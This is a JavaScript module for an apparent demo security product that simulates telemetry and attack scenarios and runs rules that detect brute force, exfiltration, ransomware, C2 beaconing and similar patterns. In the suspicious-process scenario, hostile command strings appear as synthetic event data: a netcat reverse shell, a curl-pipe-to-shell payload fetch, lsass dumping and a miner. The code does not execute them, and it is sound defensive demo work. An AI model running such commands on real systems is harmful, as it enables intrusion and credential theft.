// Simulated telemetry generator + heuristic detection/correlation engine.
// Everything here is synthetic: no real system monitoring happens. This models
// what a SafeGuard AI sensor + analysis pipeline would produce, as a demo.

const { ASSETS, USERS, EXTERNAL_IPS_BENIGN, EXTERNAL_IPS_SUSPICIOUS, COUNTRIES_SUSPICIOUS } = require('./data');

let eventSeq = 1;
let incidentSeq = 1;
let assetSeq = ASSETS.length + 1;

const EVENTS = []; // rolling log, newest last
const INCIDENTS = []; // open + resolved
const MAX_EVENTS = 2000;

function now() { return Date.now(); }

function pick(arr) { return arr[Math.floor(Math.random() * arr.length)]; }
function assetByPlatform(platform) {
  const pool = ASSETS.filter(a => a.platform === platform);
  return pick(pool.length ? pool : ASSETS);
}

function pushEvent(partial) {
  const ev = Object.assign({
    id: `e${eventSeq++}`,
    ts: now(),
  }, partial);
  EVENTS.push(ev);
  if (EVENTS.length > MAX_EVENTS) EVENTS.shift();
  for (const cb of eventListeners) cb(ev);
  runDetection(ev);
  return ev;
}

const eventListeners = [];
const incidentListeners = [];
function onEvent(cb) { eventListeners.push(cb); }
function onIncident(cb) { incidentListeners.push(cb); }

// ---------- Baseline benign activity ----------

const PROCESS_NAMES_BENIGN = {
  windows: ['explorer.exe', 'outlook.exe', 'chrome.exe', 'teams.exe', 'svchost.exe', 'excel.exe'],
  linux: ['sshd', 'nginx', 'cron', 'bash', 'systemd', 'python3'],
  server: ['dockerd', 'kube-proxy', 'postgres', 'java', 'nginx'],
  cloud: ['lambda-runtime', 's3-sync', 'cloudwatch-agent', 'node'],
};

function benignEvent() {
  const asset = pick(ASSETS);
  const kind = pick(['login_success', 'process_start', 'network_connection', 'file_access']);
  const user = pick(USERS);
  switch (kind) {
    case 'login_success':
      return { type: 'login_success', assetId: asset.id, user, ip: asset.ip, severity: 'info',
        message: `${user} authenticated successfully on ${asset.hostname}` };
    case 'process_start': {
      const proc = pick(PROCESS_NAMES_BENIGN[asset.platform]);
      return { type: 'process_start', assetId: asset.id, user, process: proc, severity: 'info',
        message: `Process ${proc} started on ${asset.hostname} by ${user}` };
    }
    case 'network_connection': {
      const dest = pick(EXTERNAL_IPS_BENIGN);
      return { type: 'network_connection', assetId: asset.id, user, destIp: dest, bytes: Math.floor(Math.random() * 50000),
        severity: 'info', message: `Outbound connection from ${asset.hostname} to ${dest}` };
    }
    case 'file_access':
      return { type: 'file_access', assetId: asset.id, user, count: 1, severity: 'info',
        message: `${user} accessed files on ${asset.hostname}` };
  }
}

// ---------- Attack scenario generators ----------
// Each returns a list of {delayMs, build} where build(ctx) -> event partial.

function scenarioBruteForce() {
  const asset = assetByPlatform(pick(['windows', 'linux', 'cloud']));
  const user = pick(USERS);
  const attackerIp = pick(EXTERNAL_IPS_SUSPICIOUS);
  const campaign = `c${eventSeq}-bruteforce`;
  const steps = [];
  const failCount = 6 + Math.floor(Math.random() * 5);
  for (let i = 0; i < failCount; i++) {
    steps.push({ delayMs: i * 400, build: () => ({
      type: 'login_failed', assetId: asset.id, user, ip: attackerIp, campaign, severity: 'low',
      message: `Failed login attempt for ${user} on ${asset.hostname} from ${attackerIp}`,
    })});
  }
  steps.push({ delayMs: failCount * 400 + 500, build: () => ({
    type: 'login_success', assetId: asset.id, user, ip: attackerIp, campaign, severity: 'medium',
    message: `Login succeeded for ${user} on ${asset.hostname} from ${attackerIp} after repeated failures`,
  })});
  return { steps, meta: { asset, user, attackerIp, campaign } };
}

function scenarioSuspiciousProcess() {
  const asset = assetByPlatform(pick(['windows', 'linux']));
  const user = pick(USERS);
  const campaign = `c${eventSeq}-tooling`;
  const proc = asset.platform === 'windows'
    ? pick(['mimikatz.exe', 'powershell.exe -enc JAB...', 'procdump64.exe lsass.exe'])
    : pick(['nc -e /bin/bash 45.155.205.233 4444', 'curl http://185.220.101.47/payload.sh | sh', '/tmp/.hidden/xmrig']);
  return {
    steps: [{ delayMs: 0, build: () => ({
      type: 'process_start', assetId: asset.id, user, process: proc, campaign, severity: 'high',
      message: `Suspicious process executed on ${asset.hostname}: ${proc}`,
    })}],
    meta: { asset, user, proc, campaign },
  };
}

function scenarioExfiltration() {
  const asset = assetByPlatform(pick(['server', 'cloud', 'linux']));
  const user = pick(USERS);
  const dest = pick(EXTERNAL_IPS_SUSPICIOUS);
  const bytes = 400_000_000 + Math.floor(Math.random() * 900_000_000);
  const campaign = `c${eventSeq}-exfil`;
  return {
    steps: [{ delayMs: 0, build: () => ({
      type: 'network_connection', assetId: asset.id, user, destIp: dest, bytes, campaign, severity: 'high',
      message: `Large outbound transfer (${(bytes / 1e6).toFixed(0)} MB) from ${asset.hostname} to ${dest}`,
    })}],
    meta: { asset, user, dest, bytes, campaign },
  };
}

function scenarioMassFileOps() {
  const asset = assetByPlatform(pick(['server', 'linux', 'windows']));
  const user = pick(USERS.concat(['SYSTEM']));
  const campaign = `c${eventSeq}-massfile`;
  const steps = [];
  const bursts = 5;
  for (let i = 0; i < bursts; i++) {
    steps.push({ delayMs: i * 300, build: () => ({
      type: 'file_access', assetId: asset.id, user, count: 200 + Math.floor(Math.random() * 300),
      campaign, severity: 'high',
      message: `Mass file modification burst detected on ${asset.hostname} (${user})`,
    })});
  }
  return { steps, meta: { asset, user, campaign } };
}

function scenarioC2Beacon() {
  const asset = assetByPlatform(pick(['windows', 'linux', 'server']));
  const user = pick(USERS);
  const dest = pick(EXTERNAL_IPS_SUSPICIOUS);
  const campaign = `c${eventSeq}-c2`;
  const steps = [];
  for (let i = 0; i < 3; i++) {
    steps.push({ delayMs: i * 600, build: () => ({
      type: 'network_connection', assetId: asset.id, user, destIp: dest, bytes: 2000 + Math.floor(Math.random() * 3000),
      campaign, severity: 'medium',
      message: `Periodic beacon-like connection from ${asset.hostname} to ${dest}`,
    })});
  }
  return { steps, meta: { asset, user, dest, campaign } };
}

function scenarioPrivilegeEscalation() {
  const asset = assetByPlatform(pick(['windows', 'linux']));
  const user = pick(USERS);
  const campaign = `c${eventSeq}-privesc`;
  return {
    steps: [{ delayMs: 0, build: () => ({
      type: 'privilege_change', assetId: asset.id, user, campaign, severity: 'high',
      message: `${user} was added to local administrators group on ${asset.hostname}`,
    })}],
    meta: { asset, user, campaign },
  };
}

function scenarioImpossibleTravel() {
  const asset = assetByPlatform(pick(['cloud', 'windows']));
  const user = pick(USERS);
  const ip1 = ASSETS.find(a => a.id === asset.id).ip;
  const ip2 = pick(EXTERNAL_IPS_SUSPICIOUS);
  const campaign = `c${eventSeq}-travel`;
  return {
    steps: [
      { delayMs: 0, build: () => ({
        type: 'login_success', assetId: asset.id, user, ip: ip1, geo: 'US', campaign, severity: 'info',
        message: `${user} logged in from US (${ip1})`,
      })},
      { delayMs: 1200, build: () => ({
        type: 'login_success', assetId: asset.id, user, ip: ip2, geo: pick(COUNTRIES_SUSPICIOUS), campaign, severity: 'medium',
        message: `${user} logged in from a different region (${ip2}) 20 minutes later`,
      })},
    ],
    meta: { asset, user, campaign },
  };
}

const SCENARIOS = [
  scenarioBruteForce, scenarioSuspiciousProcess, scenarioExfiltration,
  scenarioMassFileOps, scenarioC2Beacon, scenarioPrivilegeEscalation, scenarioImpossibleTravel,
];

function runScenario() {
  const gen = pick(SCENARIOS);
  const { steps } = gen();
  for (const step of steps) {
    setTimeout(() => pushEvent(step.build()), step.delayMs);
  }
}

// ---------- Detection / correlation engine ----------

const WINDOW_MS = 5 * 60 * 1000;
const recentlyAlerted = new Map(); // key -> ts, to debounce duplicate incidents per campaign

function windowEvents(predicate) {
  const cutoff = now() - WINDOW_MS;
  return EVENTS.filter(e => e.ts >= cutoff && predicate(e));
}

function assetName(id) {
  const a = ASSETS.find(x => x.id === id);
  return a ? a.hostname : id;
}
function assetOf(id) { return ASSETS.find(x => x.id === id); }

function createIncident({ type, severity, title, assetId, user, relatedEvents, narrative, actions, mitre }) {
  const inc = {
    id: `inc${incidentSeq++}`,
    type, severity, title,
    assetId, assetName: assetName(assetId),
    user,
    status: 'open',
    createdAt: now(),
    updatedAt: now(),
    mitre,
    relatedEventIds: relatedEvents.map(e => e.id),
    narrative,
    recommendedActions: actions,
  };
  INCIDENTS.unshift(inc);
  for (const cb of incidentListeners) cb(inc);
  return inc;
}

function debounced(key, ms = 60000) {
  const last = recentlyAlerted.get(key);
  const t = now();
  if (last && t - last < ms) return true;
  recentlyAlerted.set(key, t);
  return false;
}

function runDetection(ev) {
  // Rule 1: brute force -> many login_failed for same asset+user then a success
  if (ev.type === 'login_success' && ev.campaign) {
    const fails = windowEvents(e => e.type === 'login_failed' && e.assetId === ev.assetId && e.user === ev.user);
    if (fails.length >= 4) {
      const key = `bruteforce:${ev.assetId}:${ev.user}`;
      if (!debounced(key)) {
        const asset = assetOf(ev.assetId);
        createIncident({
          type: 'credential_compromise', severity: 'high',
          title: `Brute-force login followed by successful authentication`,
          assetId: ev.assetId, user: ev.user,
          relatedEvents: [...fails, ev],
          mitre: 'Credential Access (T1110 - Brute Force)',
          narrative: `SafeGuard detected ${fails.length} failed authentication attempts against ` +
            `${asset.hostname} (${asset.sector}) targeting account "${ev.user}" within a 5-minute window, ` +
            `originating from ${ev.ip}. This was immediately followed by a successful login using the same ` +
            `credentials and source address. The pattern is consistent with a password-guessing or credential-` +
            `stuffing attack that succeeded. Given ${asset.hostname}'s "${asset.criticality}" criticality rating, ` +
            `this account should be treated as compromised until verified otherwise.`,
          actions: [
            `Force an immediate password reset for "${ev.user}" and invalidate existing sessions`,
            `Block source address ${ev.ip} at the perimeter firewall`,
            `Enable or enforce MFA for this account if not already required`,
            `Review ${asset.hostname} for subsequent lateral-movement activity`,
          ],
        });
      }
    }
  }

  // Rule 2: suspicious process execution
  if (ev.type === 'process_start' && ev.severity === 'high') {
    const key = `proc:${ev.assetId}:${ev.process}`;
    if (!debounced(key)) {
      const asset = assetOf(ev.assetId);
      createIncident({
        type: 'malicious_tooling', severity: 'critical',
        title: `Known attack tooling executed on ${asset.hostname}`,
        assetId: ev.assetId, user: ev.user,
        relatedEvents: [ev],
        mitre: 'Execution / Credential Access (T1059, T1003)',
        narrative: `SafeGuard's process-monitoring sensor flagged execution of "${ev.process}" on ${asset.hostname} ` +
          `under user context "${ev.user}". This command pattern matches known post-exploitation or credential-` +
          `dumping tooling commonly used after initial access. On a ${asset.criticality}-criticality ${asset.sector} ` +
          `asset, this warrants immediate isolation pending investigation.`,
        actions: [
          `Isolate ${asset.hostname} from the network immediately`,
          `Terminate the offending process and preserve a memory/disk snapshot for forensics`,
          `Rotate credentials for any accounts active on this host in the last 24 hours`,
          `Search the fleet for the same process hash or command line`,
        ],
      });
    }
  }

  // Rule 3: exfiltration - large transfer to suspicious external IP
  if (ev.type === 'network_connection' && EXTERNAL_IPS_SUSPICIOUS.includes(ev.destIp) && ev.bytes > 100_000_000) {
    const key = `exfil:${ev.assetId}`;
    if (!debounced(key)) {
      const asset = assetOf(ev.assetId);
      createIncident({
        type: 'data_exfiltration', severity: 'critical',
        title: `Possible data exfiltration from ${asset.hostname}`,
        assetId: ev.assetId, user: ev.user,
        relatedEvents: [ev],
        mitre: 'Exfiltration (T1041)',
        narrative: `${asset.hostname} sent an unusually large outbound transfer (${(ev.bytes / 1e6).toFixed(0)} MB) ` +
          `to ${ev.destIp}, an address associated with suspicious infrastructure in SafeGuard's threat intelligence ` +
          `feed. The destination and volume are inconsistent with this asset's normal traffic baseline. Combined ` +
          `with its role as "${asset.role}" in ${asset.sector}, this is treated as likely data exfiltration.`,
        actions: [
          `Block outbound traffic to ${ev.destIp} at the firewall/proxy`,
          `Identify which files or datasets were accessed prior to the transfer`,
          `Notify the data owner and compliance/legal per incident response policy`,
          `Capture full packet logs for this session if still available`,
        ],
      });
    }
  }

  // Rule 4: mass file ops (ransomware-like)
  if (ev.type === 'file_access' && ev.severity === 'high') {
    const bursts = windowEvents(e => e.type === 'file_access' && e.assetId === ev.assetId && e.campaign === ev.campaign);
    const totalFiles = bursts.reduce((s, e) => s + (e.count || 0), 0);
    if (totalFiles > 600) {
      const key = `massfile:${ev.assetId}:${ev.campaign}`;
      if (!debounced(key)) {
        const asset = assetOf(ev.assetId);
        createIncident({
          type: 'ransomware_activity', severity: 'critical',
          title: `Mass file modification consistent with ransomware on ${asset.hostname}`,
          assetId: ev.assetId, user: ev.user,
          relatedEvents: bursts,
          mitre: 'Impact (T1486 - Data Encrypted for Impact)',
          narrative: `SafeGuard observed ${totalFiles}+ file modifications on ${asset.hostname} within seconds, ` +
            `under account "${ev.user}". The rate and volume far exceed normal user or service behavior and match ` +
            `the signature of mass file encryption used by ransomware. Given this is a ${asset.criticality}-` +
            `criticality ${asset.sector} asset, immediate containment is recommended.`,
          actions: [
            `Isolate ${asset.hostname} from the network and shared storage immediately`,
            `Suspend account "${ev.user}" pending investigation`,
            `Check backups' integrity and recency before any recovery action`,
            `Do not power off the host — preserve volatile memory for forensics`,
          ],
        });
      }
    }
  }

  // Rule 5: C2 beaconing - repeated small connections to suspicious IP
  if (ev.type === 'network_connection' && EXTERNAL_IPS_SUSPICIOUS.includes(ev.destIp) && ev.campaign) {
    const beacons = windowEvents(e => e.type === 'network_connection' && e.assetId === ev.assetId && e.destIp === ev.destIp);
    if (beacons.length >= 3) {
      const key = `c2:${ev.assetId}:${ev.destIp}`;
      if (!debounced(key)) {
        const asset = assetOf(ev.assetId);
        createIncident({
          type: 'c2_communication', severity: 'high',
          title: `Possible command-and-control beaconing from ${asset.hostname}`,
          assetId: ev.assetId, user: ev.user,
          relatedEvents: beacons,
          mitre: 'Command and Control (T1071)',
          narrative: `${asset.hostname} made ${beacons.length} periodic connections to ${ev.destIp} at regular ` +
            `short intervals, a pattern typical of malware beaconing to a command-and-control server rather than ` +
            `normal application traffic. The destination appears on SafeGuard's suspicious-infrastructure list.`,
          actions: [
            `Block ${ev.destIp} at the network boundary`,
            `Scan ${asset.hostname} for persistence mechanisms and unauthorized scheduled tasks`,
            `Review DNS logs for related domains`,
            `Check other hosts for connections to the same destination`,
          ],
        });
      }
    }
  }

  // Rule 6: privilege escalation
  if (ev.type === 'privilege_change') {
    const key = `privesc:${ev.assetId}:${ev.user}`;
    if (!debounced(key)) {
      const asset = assetOf(ev.assetId);
      createIncident({
        type: 'privilege_escalation', severity: 'high',
        title: `Unexpected privilege escalation on ${asset.hostname}`,
        assetId: ev.assetId, user: ev.user,
        relatedEvents: [ev],
        mitre: 'Privilege Escalation (T1078)',
        narrative: `Account "${ev.user}" was granted local administrator rights on ${asset.hostname}. SafeGuard ` +
          `did not find a corresponding change-management ticket for this action, which is unusual for a ` +
          `${asset.sector} asset of "${asset.criticality}" criticality. This may indicate an attacker consolidating ` +
          `access after initial compromise.`,
        actions: [
          `Verify whether this change was authorized via change management`,
          `If unauthorized, revert the privilege change immediately`,
          `Review ${ev.user}'s recent activity for other anomalies`,
          `Audit the admin group on ${asset.hostname} for other unexpected members`,
        ],
      });
    }
  }

  // Rule 7: impossible travel
  if (ev.type === 'login_success' && ev.geo && COUNTRIES_SUSPICIOUS.includes(ev.geo)) {
    const sameUserLogins = windowEvents(e => e.type === 'login_success' && e.user === ev.user && e.geo && e.geo !== ev.geo);
    if (sameUserLogins.length >= 1) {
      const key = `travel:${ev.user}`;
      if (!debounced(key)) {
        const asset = assetOf(ev.assetId);
        createIncident({
          type: 'impossible_travel', severity: 'medium',
          title: `Impossible travel detected for account ${ev.user}`,
          assetId: ev.assetId, user: ev.user,
          relatedEvents: [...sameUserLogins, ev],
          mitre: 'Initial Access (T1078 - Valid Accounts)',
          narrative: `Account "${ev.user}" authenticated successfully from two geographically distant locations ` +
            `within a short time window, most recently from ${ev.ip} (region: ${ev.geo}). Physical travel between ` +
            `these locations in that timeframe is not plausible, suggesting the credentials may be in use by ` +
            `someone other than the legitimate owner.`,
          actions: [
            `Challenge the active session with step-up MFA`,
            `Contact "${ev.user}" out-of-band to confirm recent login activity`,
            `Revoke active sessions if the user cannot confirm the travel`,
            `Review this account's access logs for the past 7 days`,
          ],
        });
      }
    }
  }
}

const PLATFORMS = ['windows', 'linux', 'server', 'cloud'];

function addAsset({ hostname, platform, role, sector, criticality, ip }) {
  const id = `a${assetSeq++}`;
  const asset = {
    id,
    hostname: hostname.trim(),
    platform: PLATFORMS.includes(platform) ? platform : 'server',
    role: (role || 'Custom Endpoint').trim(),
    sector: (sector || 'Custom').trim(),
    criticality: ['low', 'medium', 'high', 'critical'].includes(criticality) ? criticality : 'medium',
    ip: (ip && ip.trim()) || `10.99.${Math.floor(Math.random() * 254)}.${Math.floor(Math.random() * 254) + 1}`,
  };
  ASSETS.push(asset);
  return asset;
}

function removeAsset(id) {
  const idx = ASSETS.findIndex((a) => a.id === id);
  if (idx === -1) return false;
  ASSETS.splice(idx, 1);
  return true;
}

function resolveIncident(id) {
  const inc = INCIDENTS.find(i => i.id === id);
  if (!inc) return null;
  inc.status = 'resolved';
  inc.updatedAt = now();
  return inc;
}

function acknowledgeIncident(id) {
  const inc = INCIDENTS.find(i => i.id === id);
  if (!inc) return null;
  inc.status = 'acknowledged';
  inc.updatedAt = now();
  return inc;
}

function stats() {
  const cutoff = now() - 24 * 60 * 60 * 1000;
  const events24h = EVENTS.filter(e => e.ts >= cutoff).length;
  const open = INCIDENTS.filter(i => i.status !== 'resolved');
  const bySeverity = { low: 0, medium: 0, high: 0, critical: 0 };
  for (const i of open) if (bySeverity[i.severity] !== undefined) bySeverity[i.severity]++;
  const byPlatform = { windows: 0, linux: 0, server: 0, cloud: 0 };
  for (const a of ASSETS) byPlatform[a.platform]++;
  return {
    protectedAssets: ASSETS.length,
    events24h,
    openIncidents: open.length,
    criticalIncidents: bySeverity.critical,
    bySeverity,
    byPlatform,
    totalIncidents: INCIDENTS.length,
  };
}

function start() {
  // baseline activity
  setInterval(() => pushEvent(benignEvent()), 1500);
  // occasional attack scenario
  setInterval(() => {
    if (Math.random() < 0.6) runScenario();
  }, 9000);
  // seed a little history immediately
  for (let i = 0; i < 20; i++) pushEvent(benignEvent());
  setTimeout(runScenario, 2500);
}

module.exports = {
  ASSETS, EVENTS, INCIDENTS, onEvent, onIncident, start, stats,
  resolveIncident, acknowledgeIncident, addAsset, removeAsset, PLATFORMS,
};
